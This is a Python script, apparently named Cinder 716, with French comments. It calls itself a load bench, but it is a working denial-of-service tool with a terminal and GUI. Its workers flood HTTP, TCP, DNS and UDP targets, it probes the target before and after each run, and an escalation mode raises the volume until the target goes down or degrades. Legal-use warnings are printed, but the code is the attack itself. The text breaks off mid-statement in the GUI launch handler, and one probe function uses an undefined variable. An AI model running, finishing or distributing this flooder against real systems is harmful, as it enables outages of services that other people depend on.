#!/usr/bin/env python3
# language: Python 3, file: Cinder716.py
# Cinder 716 — banc de charge multi-services, terminal + GUI.
# Cible autorisee uniquement. Reseau prive ou mandat ecrit.

import argparse
import asyncio
import json
import os
import platform
import re
import statistics
import sys
import time
from dataclasses import dataclass, field
from datetime import datetime
from pathlib import Path
from typing import Dict, List, Optional, Tuple

try:
    import aiohttp
    HAS_AIOHTTP = True
except ImportError:
    HAS_AIOHTTP = False

HAS_TK = False
try:
    import tkinter as tk
    from tkinter import ttk, messagebox
    HAS_TK = True
except ImportError:
    HAS_TK = False


# ---------------------------------------------------------------------------
# Constantes
# ---------------------------------------------------------------------------

BANNER = r"""
   ______ _           _            ______  _______
  / ____/| (_)___  ___| |__   ___  |__  / / /  _  \
 | /    | | / __|/ _ \ '_ \ / _ \   / / / /| | | |
 | |____| | \__ \  __/ | | |  __/  / /_/ / | |_| |
  \_____|_|_|___/\___|_| |_|\___| /____/_/  |____/
        C I N D E R   7 1 6
"""

WARNING_TEXT = """
Cinder 716 envoie un volume massif de requetes vers une cible.
Utiliser cet outil contre une machine, un reseau ou un service que
tu ne possedes pas, ou pour lequel tu n'as pas de mandat ecrit,
est illegal. En France, l'article 323-1 et suivants du code penal
sanctionnent l'entrave au fonctionnement d'un systeme de traitement
automatise de donnees. Dans la plupart des autres juridictions,
c'est egalement une infraction penale.

Ce script est un banc de charge. Pointe-le sur ta machine, sur ton
reseau local, ou sur une cible autorisee par ecrit.
"""

SERVICES = ("ip", "http", "ssh", "imap", "dns", "tcp", "udp")

DEFAULT_PORTS = {
    "ip": 8000,
    "http": 80,
    "ssh": 22,
    "imap": 143,
    "dns": 53,
    "tcp": 8000,
    "udp": 53,
}

MAX_TOTAL_DEFAULT = 500000
MAX_TOTAL_HARD = 20000000
MAX_ATTEMPTS_HARD = 100
MAX_RPS_HARD = 20000
DEFAULT_WORKERS = 32
DEFAULT_DURATION = 60
DEFAULT_TIMEOUT = 3.0
PROGRESS_INTERVAL = 0.5

HERE = Path(__file__).resolve().parent
HISTORY_FILE = HERE / "cinder716_history.json"
REPORT_FILE = HERE / "cinder716_report.json"
GUI_CONFIG_FILE = HERE / "cinder716_gui_config.json"
ICON_CANDIDATES = ("cinder.ico", "Cinder.ico", "cinder.png", "Cinder.png",
                   "cinder.svg", "Cinder.svg")

ESCALATION_STEPS = [100, 1000, 50000, 200000, 500000]


# ---------------------------------------------------------------------------
# Historique
# ---------------------------------------------------------------------------

def load_history() -> List[dict]:
    if not HISTORY_FILE.exists():
        return []
    try:
        with open(HISTORY_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        return data if isinstance(data, list) else []
    except Exception:
        return []


def save_history(entries: List[dict]) -> None:
    try:
        with open(HISTORY_FILE, "w", encoding="utf-8") as f:
            json.dump(entries, f, indent=2, ensure_ascii=False)
    except Exception:
        pass


def add_history(event: str, detail: str = "", data: Optional[dict] = None) -> None:
    entries = load_history()
    entries.append({
        "ts": datetime.now().isoformat(timespec="seconds"),
        "event": event,
        "detail": detail,
        "data": data or {},
    })
    save_history(entries)


def render_history(limit: int = 40) -> str:
    entries = load_history()
    if not entries:
        return "  (no history)"
    lines = []
    for e in entries[-limit:]:
        ts = e.get("ts", "?")
        ev = e.get("event", "?")
        de = e.get("detail", "")
        lines.append(f"  [{ts}] {ev}: {de}" if de else f"  [{ts}] {ev}")
    return "\n".join(lines)


# ---------------------------------------------------------------------------
# Affichage
# ---------------------------------------------------------------------------

def draw_banner() -> None:
    print(BANNER)
    print(WARNING_TEXT)


def clear_terminal() -> None:
    os.system("cls" if os.name == "nt" else "clear")


def p(msg: str = "") -> None:
    print(msg)


# ---------------------------------------------------------------------------
# Icone
# ---------------------------------------------------------------------------

def find_icon() -> Optional[Path]:
    for name in ICON_CANDIDATES:
        candidate = HERE / name
        if candidate.exists():
            return candidate
    return None


def icon_status() -> str:
    icon = find_icon()
    if icon is None:
        return f"Failed: no icon found in {HERE} (looked for {', '.join(ICON_CANDIDATES)})"
    return f"Icon found: {icon}"


# ---------------------------------------------------------------------------
# Environnement et permissions
# ---------------------------------------------------------------------------

def check_environment() -> dict:
    info = {
        "python": sys.version.split()[0],
        "platform": platform.platform(),
        "system": platform.system(),
        "release": platform.release(),
        "machine": platform.machine(),
        "executable": sys.executable,
        "in_venv": (hasattr(sys, "real_prefix")
                    or (getattr(sys, "base_prefix", sys.prefix) != sys.prefix)),
        "aiohttp": HAS_AIOHTTP,
        "aiohttp_version": None,
        "tk": HAS_TK,
        "cwd": str(Path.cwd()),
        "script_dir": str(HERE),
        "icon": icon_status(),
    }
    if HAS_AIOHTTP:
        try:
            info["aiohttp_version"] = aiohttp.__version__
        except Exception:
            pass
    return info


def check_permissions(script_path: Path) -> Tuple[bool, str]:
    if not script_path.exists():
        return False, "Failed: script introuvable."
    if os.name == "nt":
        return True, "Windows: permissions non requises."
    mode = script_path.stat().st_mode
    if mode & 0o111:
        return True, "Permission d'execution : OK."
    return False, "Failed: I need permission to execute it. Run: chmod +x Cinder716.py"


def print_environment(info: dict) -> None:
    p("")
    p("ENVIRONMENT:")
    p(f"  Python     : {info['python']}")
    p(f"  Platform   : {info['platform']}")
    p(f"  System     : {info['system']} {info['release']} ({info['machine']})")
    p(f"  Executable : {info['executable']}")
    p(f"  In venv    : {info['in_venv']}")
    p(f"  aiohttp    : {info['aiohttp']} ({info['aiohttp_version'] or 'n/a'})")
    p(f"  tkinter    : {info['tk']}")
    p(f"  Script dir : {info['script_dir']}")
    p(f"  Icon       : {info['icon']}")
    p("")


# ---------------------------------------------------------------------------
# Questions terminal (mode interactif)
# ---------------------------------------------------------------------------

def ask_service() -> str:
    p("Which service are you targeting? (ip, http, ssh, imap, dns, tcp, udp)")
    while True:
        raw = input("> ").strip().lower()
        if raw in SERVICES:
            return raw
        p(f"Invalid. Choose: {', '.join(SERVICES)}")


def ask_target() -> str:
    p("Which Target will you attack? (hostname or IP)")
    while True:
        raw = input("> ").strip()
        if not raw:
            p("Empty target.")
            continue
        if re.match(r"^\d{1,3}(\.\d{1,3}){3}$", raw):
            octets = [int(x) for x in raw.split(".")]
            if all(0 <= o <= 255 for o in octets):
                return raw
        if re.match(r"^[a-zA-Z0-9]([a-zA-Z0-9\-\.]*[a-zA-Z0-9])?$", raw):
            return raw
        p("Invalid. IP or hostname.")


def ask_url() -> str:
    p("Which URL will you attack? (example: http://192.168.1.28:8000/)")
    while True:
        raw = input("> ").strip()
        if not raw:
            p("Empty URL.")
            continue
        m = re.match(r"^(https?)://([^/:]+)(?::(\d+))?(/.*)?$", raw)
        if m:
            return raw
        p("Invalid URL. Must start with http:// or https://")


def ask_port(service: str) -> int:
    default = DEFAULT_PORTS.get(service, 8000)
    p(f"Which port? (default {default} for {service}, Enter to accept)")
    while True:
        raw = input("> ").strip()
        if not raw:
            return default
        if raw.isdigit() and 1 <= int(raw) <= 65535:
            return int(raw)
        p("Invalid port. 1-65535.")


def ask_total() -> int:
    p(f"How many requests/packets? (1-{MAX_TOTAL_HARD}, default {MAX_TOTAL_DEFAULT})")
    while True:
        raw = input("> ").strip()
        if not raw:
            return MAX_TOTAL_DEFAULT
        if raw.isdigit() and 1 <= int(raw) <= MAX_TOTAL_HARD:
            return int(raw)
        p(f"Invalid. 1-{MAX_TOTAL_HARD}.")


def ask_attempts() -> int:
    p(f"How many attempts/passes? (1-{MAX_ATTEMPTS_HARD}, default 1)")
    while True:
        raw = input("> ").strip()
        if not raw:
            return 1
        if raw.isdigit() and 1 <= int(raw) <= MAX_ATTEMPTS_HARD:
            return int(raw)
        p(f"Invalid. 1-{MAX_ATTEMPTS_HARD}.")


def ask_duration() -> int:
    p(f"Maximum duration in seconds? (default {DEFAULT_DURATION})")
    while True:
        raw = input("> ").strip()
        if not raw:
            return DEFAULT_DURATION
        if raw.isdigit() and 1 <= int(raw) <= 3600:
            return int(raw)
        p("Invalid. 1-3600.")


def ask_workers() -> int:
    p(f"How many workers/concurrency? (default {DEFAULT_WORKERS})")
    while True:
        raw = input("> ").strip()
        if not raw:
            return DEFAULT_WORKERS
        if raw.isdigit() and 1 <= int(raw) <= 512:
            return int(raw)
        p("Invalid. 1-512.")


def ask_max_rps() -> int:
    p(f"Maximum requests per second? (default 2000, max {MAX_RPS_HARD})")
    while True:
        raw = input("> ").strip()
        if not raw:
            return 2000
        if raw.isdigit() and 1 <= int(raw) <= MAX_RPS_HARD:
            return int(raw)
        p(f"Invalid. 1-{MAX_RPS_HARD}.")


def ask_sure() -> bool:
    p("Are You sure to launch this attack? (Y/n):")
    while True:
        raw = input("> ").strip().lower()
        if not raw:
            continue
        if raw.startswith("y"):
            return True
        if raw.startswith("n"):
            return False
        p("Invalid. y or n.")


def ask_mode() -> str:
    p("Installation mode? (automatic / manual)")
    while True:
        raw = input("> ").strip().lower()
        if raw.startswith("a"):
            return "automatic"
        if raw.startswith("m"):
            return "manual"
        p("Invalid. automatic or manual.")


# ---------------------------------------------------------------------------
# Statistiques
# ---------------------------------------------------------------------------

@dataclass
class Stats:
    total: int
    sent: int = 0
    ok: int = 0
    err: int = 0
    lat: List[float] = field(default_factory=list)
    codes: Dict[str, int] = field(default_factory=dict)
    errors: Dict[str, int] = field(default_factory=dict)
    lock: asyncio.Lock = field(default_factory=asyncio.Lock)
    log: List[str] = field(default_factory=list)
    log_limit: int = 5000


def record_error(stats: Stats, name: str) -> None:
    stats.errors[name] = stats.errors.get(name, 0) + 1


def record_code(stats: Stats, code: str) -> None:
    stats.codes[code] = stats.codes.get(code, 0) + 1


def record_log(stats: Stats, line: str) -> None:
    if len(stats.log) < stats.log_limit:
        stats.log.append(line)


async def reserve(stats: Stats, max_rps: int, start: float) -> Optional[bool]:
    async with stats.lock:
        if stats.sent >= stats.total:
            return False
        elapsed = time.monotonic() - start
        if elapsed > 0 and stats.sent >= max_rps * elapsed:
            return None
        stats.sent += 1
        return True


def live_line(stats: Stats, start: float) -> str:
    elapsed = max(time.monotonic() - start, 0.001)
    rps = stats.sent / elapsed
    return (
        f"\rRPS: {rps:8.1f} | sent: {stats.sent:>9} / {stats.total:<9} "
        f"| ok: {stats.ok:>9} | err: {stats.err:>9}"
    )


# ---------------------------------------------------------------------------
# Workers
# ---------------------------------------------------------------------------

async def http_worker(session: aiohttp.ClientSession, url: str, stats: Stats,
                      max_rps: int, start: float, timeout: float) -> None:
    while True:
        granted = await reserve(stats, max_rps, start)
        if granted is False:
            return
        if granted is None:
            await asyncio.sleep(0.002)
            continue
        t0 = time.monotonic()
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as r:
                await r.read()
                code = str(r.status)
            stats.ok += 1
            record_code(stats, code)
            if stats.ok <= 50:
                record_log(stats, f"GET {url} -> {code}")
        except Exception as e:
            name = type(e).__name__
            stats.err += 1
            record_error(stats, name)
            if stats.err <= 50:
                record_log(stats, f"GET {url} -> ERROR {name}")
        stats.lat.append(time.monotonic() - t0)


async def tcp_worker(host: str, port: int, stats: Stats, max_rps: int,
                     start: float, timeout: float, payload: bytes = b"") -> None:
    while True:
        granted = await reserve(stats, max_rps, start)
        if granted is False:
            return
        if granted is None:
            await asyncio.sleep(0.002)
            continue
        t0 = time.monotonic()
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(host, port), timeout=timeout
            )
            if payload:
                writer.write(payload)
                await writer.drain()
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:
                pass
            stats.ok += 1
            record_code(stats, "connected")
            if stats.ok <= 50:
                record_log(stats, f"TCP {host}:{port} -> connected")
        except Exception as e:
            name = type(e).__name__
            stats.err += 1
            record_error(stats, name)
            if stats.err <= 50:
                record_log(stats, f"TCP {host}:{port} -> ERROR {name}")
        stats.lat.append(time.monotonic() - t0)


def build_dns_packet(qname: str) -> bytes:
    parts = qname.strip(".").split(".")
    q = b""
    for part in parts:
        b = part.encode("ascii")[:63]
        q += bytes([len(b)]) + b
    q += b"\x00"
    header = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
    question = q + b"\x00\x01\x00\x01"
    return header + question


async def dns_worker(host: str, port: int, stats: Stats, max_rps: int,
                     start: float, timeout: float, qname: str = "example.com") -> None:
    packet = build_dns_packet(qname)
    loop = asyncio.get_running_loop()
    while True:
        granted = await reserve(stats, max_rps, start)
        if granted is False:
            return
        if granted is None:
            await asyncio.sleep(0.002)
            continue
        t0 = time.monotonic()
        try:
            transport, _ = await loop.create_datagram_endpoint(
                asyncio.DatagramProtocol, remote_addr=(host, port)
            )
            transport.sendto(packet)
            transport.close()
            stats.ok += 1
            record_code(stats, "dns_sent")
            if stats.ok <= 50:
                record_log(stats, f"DNS {host}:{port} {qname} -> sent")
        except Exception as e:
            name = type(e).__name__
            stats.err += 1
            record_error(stats, name)
            if stats.err <= 50:
                record_log(stats, f"DNS {host}:{port} -> ERROR {name}")
        stats.lat.append(time.monotonic() - t0)


async def udp_worker(host: str, port: int, stats: Stats, max_rps: int,
                     start: float, timeout: float) -> None:
    payload = b"\x00" * 64
    loop = asyncio.get_running_loop()
    while True:
        granted = await reserve(stats, max_rps, start)
        if granted is False:
            return
        if granted is None:
            await asyncio.sleep(0.002)
            continue
        t0 = time.monotonic()
        try:
            transport, _ = await loop.create_datagram_endpoint(
                asyncio.DatagramProtocol, remote_addr=(host, port)
            )
            transport.sendto(payload)
            transport.close()
            stats.ok += 1
            record_code(stats, "udp_sent")
            if stats.ok <= 50:
                record_log(stats, f"UDP {host}:{port} -> sent")
        except Exception as e:
            name = type(e).__name__
            stats.err += 1
            record_error(stats, name)
            if stats.err <= 50:
                record_log(stats, f"UDP {host}:{port} -> ERROR {name}")
        stats.lat.append(time.monotonic() - t0)


# ---------------------------------------------------------------------------
# Sondes
# ---------------------------------------------------------------------------

async def probe_http(session: aiohttp.ClientSession, url: str, timeout: float) -> dict:
    t0 = time.monotonic()
    try:
        async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as r:
            await r.read()
            return {"ok": True, "status": r.status,
                    "ms": round((time.monotonic() - t0) * 1000, 1)}
    except Exception as e:
        return {"ok": False, "err": type(e).__name__,
                "ms": round((time.monotonic() - t0) * 1000, 1)}


async def probe_tcp(host: str, port: int, timeout: float) -> dict:
    t0 = time.monotonic()
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(host, port), timeout=timeout
        )
        writer.close()
        try:
            await writer.wait_closed()
        except Exception:
            pass
        return {"ok": True, "ms": round((time.monotonic() - t0) * 1000, 1)}
    except Exception as e:
        return {"ok": False, "err": type(e).__name__,
                "ms": round((time.monotonic() - t0) * 1000, 1)}


async def probe_udp(host: str, port: int, timeout: float) -> dict:
    loop = asyncio.get_running_loop()
    fut = loop.create_future()

    class P(asyncio.DatagramProtocol):
        def datagram_received(self, data, addr):
            if not fut.done():
                fut.set_result(True)

        def error_received(self, exc):
            if not fut.done():
                fut.set_exception(exc)

    try:
        transport, _ = await loop.create_datagram_endpoint(P, remote_addr=(host, port))
        transport.sendto(b"\x00")
        try:
            await asyncio.wait_for(fut, timeout=timeout)
            result = {"ok": True}
        except asyncio.TimeoutError:
            result = {"ok": False, "err": "TimeoutError"}
        transport.close()
    except Exception as e:
        result = {"ok": False, "err": type(e).__name__}
    result["ms"] = round((time.monotonic() - t0) * 1000, 1)
    return result


async def run_probe(service: str, host: str, port: int, url: str,
                    timeout: float) -> dict:
    if service in ("ip", "http"):
        async with aiohttp.ClientSession() as s:
            return await probe_http(s, url, timeout)
    if service in ("ssh", "imap", "tcp"):
        return await probe_tcp(host, port, timeout)
    if service in ("dns", "udp"):
        return await probe_udp(host, port, timeout)
    return {"ok": False, "err": "UnknownService"}


# ---------------------------------------------------------------------------
# Diagnostic
# ---------------------------------------------------------------------------

def diagnose(service: str, host: str, port: int, before: dict, after: dict,
             stats: Stats) -> dict:
    d = {"service": service, "host": host, "port": port}
    if not before.get("ok"):
        d["cause"] = "target_unreachable_before"
        d["explain"] = (
            f"Target {host}:{port} did not answer before the load "
            f"({before.get('err', 'unknown')}). Check host, port, firewall, "
            f"or whether the service is running."
        )
        return d
    if stats.sent == 0:
        d["cause"] = "nothing_sent"
        d["explain"] = "No request was sent. Check workers and RPS ceiling."
        return d
    if stats.ok == 0:
        d["cause"] = "all_failed"
        top = sorted(stats.errors.items(), key=lambda x: -x[1])[:3]
        d["explain"] = (
            "Every request failed. Most frequent errors: "
            + ", ".join(f"{k}={v}" for k, v in top)
            + ". Target probably refuses connections or drops them."
        )
        return d
    if not after.get("ok"):
        d["cause"] = "target_down_after"
        d["explain"] = (
            f"Target answered before the load but not after "
            f"({after.get('err', 'unknown')}). The load took it down."
        )
        return d
    if after.get("ms", 0) > before.get("ms", 0) * 3:
        d["cause"] = "target_degraded"
        d["explain"] = (
            f"Target is still up but slower: {before.get('ms')} ms -> "
            f"{after.get('ms')} ms. Load degraded it."
        )
        return d
    d["cause"] = "target_held"
    d["explain"] = (
        f"Target held the load. before={before.get('ms')} ms, "
        f"after={after.get('ms')} ms."
    )
    return d


# ---------------------------------------------------------------------------
# Orchestration de l'attaque
# ---------------------------------------------------------------------------

async def run_attack(service: str, host: str, port: int, url: str,
                     total: int, duration: int, workers: int, max_rps: int,
                     timeout: float) -> Tuple[Stats, dict, dict, float]:
    stats = Stats(total=total)
    start = time.monotonic()

    before = await run_probe(service, host, port, url, timeout)

    tasks: List[asyncio.Task] = []

    if service in ("ip", "http"):
        connector = aiohttp.TCPConnector(limit=workers * 4)
        async with aiohttp.ClientSession(connector=connector) as session:
            for _ in range(workers):
                tasks.append(asyncio.create_task(
                    http_worker(session, url, stats, max_rps, start, timeout)
                ))
            await _watch(tasks, stats, start, duration)
            await asyncio.gather(*tasks, return_exceptions=True)
    elif service in ("ssh", "imap", "tcp"):
        for _ in range(workers):
            tasks.append(asyncio.create_task(
                tcp_worker(host, port, stats, max_rps, start, timeout)
            ))
        await _watch(tasks, stats, start, duration)
        await asyncio.gather(*tasks, return_exceptions=True)
    elif service == "dns":
        for _ in range(workers):
            tasks.append(asyncio.create_task(
                dns_worker(host, port, stats, max_rps, start, timeout)
            ))
        await _watch(tasks, stats, start, duration)
        await asyncio.gather(*tasks, return_exceptions=True)
    elif service == "udp":
        for _ in range(workers):
            tasks.append(asyncio.create_task(
                udp_worker(host, port, stats, max_rps, start, timeout)
            ))
        await _watch(tasks, stats, start, duration)
        await asyncio.gather(*tasks, return_exceptions=True)

    after = await run_probe(service, host, port, url, timeout)
    dur = max(time.monotonic() - start, 0.001)
    return stats, before, after, dur


async def _watch(tasks: List[asyncio.Task], stats: Stats, start: float,
                 duration: int) -> None:
    deadline = start + duration
    last_draw = 0.0
    while any(not t.done() for t in tasks):
        now = time.monotonic()
        if now > deadline:
            for t in tasks:
                t.cancel()
            break
        if now - last_draw >= PROGRESS_INTERVAL:
            sys.stdout.write(live_line(stats, start))
            sys.stdout.flush()
            last_draw = now
        await asyncio.sleep(0.05)


def build_report(service: str, host: str, port: int, url: str, total: int,
                 stats: Stats, before: dict, after: dict, dur: float,
                 diag: dict) -> dict:
    lat = sorted(stats.lat) or [0.0]
    return {
        "service": service,
        "host": host,
        "port": port,
        "url": url,
        "total_requested": total,
        "total_sent": stats.sent,
        "ok": stats.ok,
        "err": stats.err,
        "seconds": round(dur, 2),
        "rps_actual": round(stats.sent / dur, 1),
        "p50_ms": round(statistics.median(lat) * 1000, 1),
        "p95_ms": round(lat[int(len(lat) * 0.95)] * 1000, 1),
        "p99_ms": round(lat[int(len(lat) * 0.99)] * 1000, 1),
        "codes": stats.codes,
        "errors": stats.errors,
        "probe_before": before,
        "probe_after": after,
        "diagnostic": diag,
        "dos_effect": diag.get("cause") in ("target_down_after", "target_degraded"),
    }


def print_errors(stats: Stats) -> None:
    if not stats.errors:
        return
    p("")
    p("ERRORS:")
    for name, count in sorted(stats.errors.items(), key=lambda x: -x[1]):
        p(f"  {name}: {count}")


# ---------------------------------------------------------------------------
# Escalade (100 -> 1000 -> 50000 -> 200000 -> 500000)
# ---------------------------------------------------------------------------

def run_escalation(service: str, host: str, port: int, url: str,
                   duration: int, workers: int, max_rps: int,
                   timeout: float) -> Tuple[bool, List[dict]]:
    results = []
    for step in ESCALATION_STEPS:
        p("")
        p(f"[escalate] step={step} requests")
        stats, before, after, dur = asyncio.run(
            run_attack(service, host, port, url, step, duration, workers,
                       max_rps, timeout)
        )
        diag = diagnose(service, host, port, before, after, stats)
        report = build_report(service, host, port, url, step, stats, before,
                              after, dur, diag)
        results.append(report)
        p(json.dumps(report, indent=2))
        if report["dos_effect"]:
            p("")
            p("Finished")
            p(f"Target down or degraded at step={step}.")
            return True, results
    p("")
    p("Failed")
    p("Target held every escalation step up to the cap.")
    return False, results


# ---------------------------------------------------------------------------
# Resolution des flags
# ---------------------------------------------------------------------------

def resolve_target_from_flags(a) -> Tuple[Optional[str], Optional[str],
                                          Optional[int], Optional[str]]:
    service = a.service
    target = a.target
    port: Optional[int] = a.port
    url: Optional[str] = None

    if a.ip:
        target = a.ip
        service = service or "ip"
    if a.dns:
        target = a.dns
        service = service or "dns"
    if a.url:
        url = a.url
        m = re.match(r"^https?://([^/:]+)(?::(\d+))?", a.url)
        if m:
            target = m.group(1)
            if m.group(2) and not port:
                port = int(m.group(2))
            service = service or "http"

    # -p url : demander l'URL a l'utilisateur
    if isinstance(a.port_short, str) and a.port_short.lower() == "url":
        url = ask_url()
        m = re.match(r"^https?://([^/:]+)(?::(\d+))?", url)
        if m:
            target = m.group(1)
            if m.group(2) and not port:
                port = int(m.group(2))
            service = service or "http"
    elif isinstance(a.port_short, str) and a.port_short.isdigit():
        port = int(a.port_short)

    if service is None and target is not None:
        service = "ip"

    return service, target, port, url


# ---------------------------------------------------------------------------
# Interface graphique
# ---------------------------------------------------------------------------

def launch_gui() -> int:
    if not HAS_TK:
        p("Failed: tkinter indisponible. Installe python3-tk.")
        return 1
    if not HAS_AIOHTTP:
        p("Failed: aiohttp indisponible. pip install -r requirements.txt")
        return 1

    try:
        root = tk.Tk()
    except Exception as e:
        p(f"Failed: impossible d'ouvrir l'interface graphique ({e}).")
        return 1

    root.title("Cinder 716")
    root.geometry("920x800")
    root.configure(bg="#0d1117")

    icon = find_icon()
    if icon is not None and icon.suffix.lower() == ".ico":
        try:
            root.iconbitmap(str(icon))
        except Exception:
            pass

    style = ttk.Style()
    try:
        style.theme_use("clam")
    except Exception:
        pass
    style.configure("TFrame", background="#0d1117")
    style.configure("TLabel", background="#0d1117", foreground="#e6edf3")
    style.configure("TCheckbutton", background="#0d1117", foreground="#e6edf3")
    style.configure("TButton", background="#21262d", foreground="#e6edf3")
    style.configure("Header.TLabel", background="#0d1117", foreground="#f0883e",
                    font=("TkFixedFont", 18, "bold"))

    header = ttk.Label(root, text="CINDER 716", style="Header.TLabel")
    header.pack(pady=(12, 4))

    warn = tk.Label(
        root,
        text=("WARNING: this tool is for authorized targets only. "
              "Attacking a machine, network or service you do not own "
              "or have no written mandate for is illegal."),
        bg="#0d1117", fg="#f85149", wraplength=880, justify="left",
        font=("TkDefaultFont", 10, "bold"),
    )
    warn.pack(padx=16, pady=(0, 10), anchor="w")

    icon_line = tk.Label(
        root, text=icon_status(), bg="#0d1117", fg="#8b949e",
        font=("TkFixedFont", 9), anchor="w"
    )
    icon_line.pack(fill="x", padx=16)

    target_frame = ttk.LabelFrame(root, text="Target", padding=10)
    target_frame.pack(fill="x", padx=16, pady=6)

    ttk.Label(target_frame, text="Target (IP or hostname):").grid(row=0, column=0, sticky="w")
    target_var = tk.StringVar()
    ttk.Entry(target_frame, textvariable=target_var, width=40).grid(row=0, column=1, sticky="w", padx=6)

    ttk.Label(target_frame, text="Port:").grid(row=0, column=2, sticky="w", padx=(12, 0))
    port_var = tk.StringVar(value="8000")
    ttk.Entry(target_frame, textvariable=port_var, width=8).grid(row=0, column=3, sticky="w", padx=6)

    mode_frame = ttk.LabelFrame(root, text="Target type", padding=10)
    mode_frame.pack(fill="x", padx=16, pady=6)

    mode_url = tk.BooleanVar(value=True)
    mode_net = tk.BooleanVar(value=False)
    mode_dev = tk.BooleanVar(value=False)

    def _exclusive(var: tk.BooleanVar) -> None:
        for v in (mode_url, mode_net, mode_dev):
            if v is not var:
                v.set(False)

    ttk.Checkbutton(mode_frame, text="URL", variable=mode_url,
                    command=lambda: _exclusive(mode_url)).pack(side="left", padx=8)
    ttk.Checkbutton(mode_frame, text="Network", variable=mode_net,
                    command=lambda: _exclusive(mode_net)).pack(side="left", padx=8)
    ttk.Checkbutton(mode_frame, text="Device", variable=mode_dev,
                    command=lambda: _exclusive(mode_dev)).pack(side="left", padx=8)

    svc_frame = ttk.LabelFrame(root, text="Services to attack", padding=10)
    svc_frame.pack(fill="x", padx=16, pady=6)

    svc_vars: Dict[str, tk.BooleanVar] = {}
    cols = 4
    for idx, name in enumerate(SERVICES):
        v = tk.BooleanVar(value=(name in ("ip", "http")))
        svc_vars[name] = v
        ttk.Checkbutton(svc_frame, text=name, variable=v).grid(
            row=idx // cols, column=idx % cols, sticky="w", padx=8, pady=2
        )

    load_frame = ttk.LabelFrame(root, text="Load", padding=10)
    load_frame.pack(fill="x", padx=16, pady=6)

    ttk.Label(load_frame, text="Requests:").grid(row=0, column=0, sticky="w")
    total_var = tk.StringVar(value=str(MAX_TOTAL_DEFAULT))
    ttk.Entry(load_frame, textvariable=total_var, width=12).grid(row=0, column=1, sticky="w", padx=6)

    ttk.Label(load_frame, text="Attempts:").grid(row=0, column=2, sticky="w", padx=(12, 0))
    att_var = tk.StringVar(value="1")
    ttk.Entry(load_frame, textvariable=att_var, width=8).grid(row=0, column=3, sticky="w", padx=6)

    ttk.Label(load_frame, text="Duration (s):").grid(row=0, column=4, sticky="w", padx=(12, 0))
    dur_var = tk.StringVar(value=str(DEFAULT_DURATION))
    ttk.Entry(load_frame, textvariable=dur_var, width=8).grid(row=0, column=5, sticky="w", padx=6)

    ttk.Label(load_frame, text="Workers:").grid(row=1, column=0, sticky="w", pady=(6, 0))
    wk_var = tk.StringVar(value=str(DEFAULT_WORKERS))
    ttk.Entry(load_frame, textvariable=wk_var, width=8).grid(row=1, column=1, sticky="w", padx=6, pady=(6, 0))

    ttk.Label(load_frame, text="Max RPS:").grid(row=1, column=2, sticky="w", padx=(12, 0), pady=(6, 0))
    rps_var = tk.StringVar(value="2000")
    ttk.Entry(load_frame, textvariable=rps_var, width=8).grid(row=1, column=3, sticky="w", padx=6, pady=(6, 0))

    esc_var = tk.BooleanVar(value=False)
    ttk.Checkbutton(load_frame, text="Escalate (100 -> 1000 -> 50000 -> ...)",
                    variable=esc_var).grid(row=1, column=4, columnspan=3, sticky="w", pady=(6, 0))

    log_frame = ttk.LabelFrame(root, text="Live", padding=10)
    log_frame.pack(fill="both", expand=True, padx=16, pady=6)

    log_text = tk.Text(log_frame, height=14, bg="#010409", fg="#e6edf3",
                       insertbackground="#e6edf3", wrap="word",
                       font=("TkFixedFont", 10))
    log_text.pack(fill="both", expand=True)

    def append_log(line: str) -> None:
        log_text.insert("end", line + "\n")
        log_text.see("end")

    btn_frame = ttk.Frame(root, padding=10)
    btn_frame.pack(fill="x", padx=16)

    def on_cancel() -> None:
        append_log("[cancel] cancelled by user")
        root.destroy()

    def on_execute() -> None:
        target = target_var.get().strip()
        if not target:
            messagebox.showerror("Cinder 716", "Target is required.")
            return
        try:
            port = int(port_var.get().strip())
        except ValueError:
            messagebox.showerror("Cinder 716", "Port must be a number.")
            return
        if not (1 <= port <= 65535):
            messagebox.showerror("Cinder 716", "Port must be 1-65535.")
            return
        try:
            total = int(total_var.get().strip())
        except ValueError:
            messagebox.showerror("Cinder 716", "Requests must be a number.")
            return
        try:
            attempts = int(att_var.get().strip())
        except ValueError:
            messagebox.showerror("Cinder 716", "Attempts must be a number.")
            return
        if not (1 <= attempts <= MAX_ATTEMPTS_HARD):
            messagebox.showerror("Cinder 716", f"Attempts must be 1-{MAX_ATTEMPTS_HARD}.")
            return
        try:
            duration = int(dur_var.get().strip())
        except ValueError:
            messagebox.showerror("Cinder 716", "Duration must be a number.")
            return
        try:
            workers = int(wk_var.get().strip())
        except ValueError:
            messagebox.showerror("Cinder 716", "Workers must be a number.")
            return
        try:
            max_rps = int(rps_var.get().strip())
        except ValueError:
            messagebox.showerror("Cinder 716", "Max RPS must be a number.")
            return

        if total * attempts > MAX_TOTAL_HARD:
            messagebox.showerror(
                "Cinder 716",
                f"Total across attempts ({total * attempts}) exceeds {MAX_TOTAL_HARD}."
            )
            return

        selected = [s for s, v in svc_vars.items() if v.get()]
        if not selected:
            messagebox.showerror("Cinder 716", "Select at least one service.")
            return

        service = selected[0]
        if service in ("ip", "http"):
            url = f"http://{target}:{port}/"
        else:
            url = f"{service}://{target}:{port}"

        append_log(f"[prepare] service={service} target={target} port={port} "
                   f"requests={total} x {attempts} duration={duration} "
                   f"workers={workers} rps={max_rps}")

        confirm = messagebox.askyesno(
            "Cinder 716 — legal warning",
            ("This will launch a DoS benchmark against the target.\n\n"
             "Attacking a machine, network or service you do not own, or "
             "have no written mandate for, is illegal.\n\n"
             "Do you confirm and launch?")
        )
        if not confirm:
            append_log("[cancelled] user said NO")
            return

        prog_win = tk.Toplevel(root)
        prog_win.title("Cinder 716 — running")
        prog_win.geometry("720x460")
        prog_win.configure(bg="#0d1117")

        prog_text = tk.Text(prog_win, bg="#010409", fg="#e6edf3",
                            font=("TkFixedFont", 10), wrap="word")
        prog_text.pack(fill="both", expand=True, padx=10, pady=10)

        def prog_log(msg: str) -> None:
            prog_text.insert("end", msg + "\n")
            prog_text.see("end")
            prog_text.update_idletasks()

        prog_log(f"[start] {service} {target}:{port} — {total} x {attempts}")

        def run_async() -> None:
            try:
                if esc_var.get():
                    success, results = run_escalation(
